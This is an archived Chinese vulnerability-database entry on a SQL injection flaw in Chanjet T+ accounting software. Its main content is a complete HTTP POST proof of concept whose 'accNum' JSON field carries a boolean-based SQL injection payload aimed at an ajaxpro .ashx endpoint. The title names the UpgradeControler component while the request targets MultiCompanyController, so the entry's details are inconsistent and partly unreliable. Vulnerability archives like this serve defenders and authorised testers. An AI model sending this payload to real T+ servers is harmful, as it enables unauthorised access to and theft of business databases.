---
title: 畅捷通T+ Ufida.T.SM.UIP.Upgrade.UpgradeControler,Ufida.T.SM.UIP.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 畅捷通
published: '2023-12-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/3eb8b906-b205-493f-a8de-43b0fdc45e31
biupoc_url: https://poc.biu.life/ti/D5eNp8gukQs3FmNpNaLcfX_uKuH0-20DA4eqrlW8rSWraC1xSibZON9HjkbLlZPcIrsh1cJCEcN-BZEnDt7MSW35NpPPqHzqz-fLb9vX4PhGVvkvtwWzok0d6COl
references:
- https://stack.chaitin.com/vuldb/detail/3eb8b906-b205-493f-a8de-43b0fdc45e31
---

# 畅捷通T+ Ufida.T.SM.UIP.Upgrade.UpgradeControler,Ufida.T.SM.UIP.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D5eNp8gukQs3FmNpNaLcfX_uKuH0-20DA4eqrlW8rSWraC1xSibZON9HjkbLlZPcIrsh1cJCEcN-BZEnDt7MSW35NpPPqHzqz-fLb9vX4PhGVvkvtwWzok0d6COl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：畅捷通
- **收录日期**：2023-12-21
- **PoC 状态**：Public

## 描述

畅捷通T+ Ufida.T.SM.UIP.Upgrade.UpgradeControler,Ufida.T.SM.UIP.ashx SQL注入漏洞，攻击者可利用此漏洞获取服务器敏感信息

## PoC

```http
POST /tplus/ajaxpro/Ufida.T.SM.UIP.MultiCompanyController,Ufida.T.SM.UIP.ashx?method=CheckMutex HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.445.106 Safari/537.36
Content-Length: 248
Connection: close
Content-Type: application/json
Accept-Encoding: gzip

{"accNum": "3' AND 5227 IN (SELECT (CHAR(113)+CHAR(118)+CHAR(112)+CHAR(120)+CHAR(113)+(SELECT (CASE WHEN (5227=5227) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(112)+CHAR(107)+CHAR(120)+CHAR(113)))-- NCab", "functionTag": "SYS0104", "url": ""}
```

独立文件：[`pocs/2023/2023_畅捷通t-ufida-t-sm-uip-upgrade-upgradecontroler-ufida-t-sm-uip-ashx-sql注入漏洞.http`](../../pocs/2023/2023_畅捷通t-ufida-t-sm-uip-upgrade-upgradecontroler-ufida-t-sm-uip-ashx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/3eb8b906-b205-493f-a8de-43b0fdc45e31
